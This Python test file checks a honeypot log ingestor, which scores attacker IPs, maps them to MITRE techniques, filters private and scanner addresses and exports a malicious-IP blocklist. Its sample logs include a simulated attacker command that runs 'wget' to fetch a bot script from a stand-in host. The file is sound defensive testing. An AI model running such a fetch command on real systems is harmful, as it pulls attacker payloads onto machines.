"""Tests for Cloud Cowrie Honeypot ingestor, TI refiner, and EDL feed integration."""
from __future__ import annotations

import json
from datetime import UTC, datetime
from pathlib import Path

from analyzer.cowrie_ingestor import aggregate_cowrie_events
from analyzer.deception_containment import MaliciousIpFeed
from scripts.pull_cloud_honeypot import ingest_cowrie_batch


def _sample_cowrie_lines() -> list[str]:
    return [
        # Real-style public attacker: brute force + shell command + malware download -> score 125
        json.dumps({"eventid": "cowrie.login.failed", "src_ip": "198.51.100.77", "username": "root", "timestamp": "2026-12-02T00:01:00Z"}),
        json.dumps({"eventid": "cowrie.command.input", "src_ip": "198.51.100.77", "input": "uname -a; wget http://203.0.113.9/bot.sh", "timestamp": "2026-12-02T00:01:05Z"}),
        json.dumps({"eventid": "cowrie.session.file_download", "src_ip": "198.51.100.77", "url": "http://203.0.113.9/bot.sh", "timestamp": "2026-12-02T00:01:06Z"}),
        # Single low-score connect only -> score 5 (below threshold 40)
        json.dumps({"eventid": "cowrie.session.connect", "src_ip": "203.0.113.55", "timestamp": "2026-12-02T00:02:00Z"}),
        # Private/protected IP -> must be rejected
        json.dumps({"eventid": "cowrie.command.input", "src_ip": "10.77.30.20", "input": "id", "timestamp": "2026-12-02T00:02:10Z"}),
        json.dumps({"eventid": "cowrie.command.input", "src_ip": "8.8.8.8", "input": "id", "timestamp": "2026-12-02T00:02:11Z"}),
        # Excluded benign research scanner CIDR
        json.dumps({"eventid": "cowrie.command.input", "src_ip": "192.0.2.15", "input": "ls", "timestamp": "2026-12-02T00:02:12Z"}),
    ]


def test_aggregate_cowrie_events_scores_filters_and_maps_mitre():
    profiles, stats = aggregate_cowrie_events(
        _sample_cowrie_lines(),
        require_public_ip=True,
        scanner_exclude_cidrs=("192.0.2.0/24",),
        min_score=40,
    )
    assert len(profiles) == 1
    p = profiles[0]
    assert p.ip == "198.51.100.77"
    assert p.score == 125
    assert "T1110.001" in p.mitre_techniques
    assert "T1059.004" in p.mitre_techniques
    assert "T1105" in p.mitre_techniques
    assert stats["skipped_protected_or_private"] == 2
    assert stats["skipped_research_scanner"] == 1


def test_ingest_cowrie_batch_populates_watchlist_edl_and_deduplicates(tmp_path: Path):
    now = datetime(2026, 12, 2, 1, 0, 0, tzinfo=UTC)
    watchlist = tmp_path / "watchlist.json"
    briefings = tmp_path / "briefings.json"
    cursor = tmp_path / "cursor.json"

    r1 = ingest_cowrie_batch(
        _sample_cowrie_lines(),
        watchlist_path=watchlist,
        briefings_path=briefings,
        cursor_path=cursor,
        scanner_exclude_cidrs=("192.0.2.0/24",),
        clock=lambda: now,
    )
    assert r1["qualified_attackers"] == 1
    assert r1["recorded"] == 1
    assert r1["skipped_duplicates"] == 0

    # Re-ingesting the same batch must deduplicate
    r2 = ingest_cowrie_batch(
        _sample_cowrie_lines(),
        watchlist_path=watchlist,
        briefings_path=briefings,
        cursor_path=cursor,
        scanner_exclude_cidrs=("192.0.2.0/24",),
        clock=lambda: now,
    )
    assert r2["recorded"] == 0
    assert r2["skipped_duplicates"] == 1

    # Verify EDL feed contains the public attacker and excludes protected/private/scanner IPs
    feed = MaliciousIpFeed(watchlist, clock=lambda: now)
    edl = feed.export_edl_text()
    assert "198.51.100.77" in edl
    assert "10.77.30.20" not in edl
    assert "8.8.8.8" not in edl
    assert "192.0.2.15" not in edl
    assert "# Active-IPv4-Count: 1" in edl
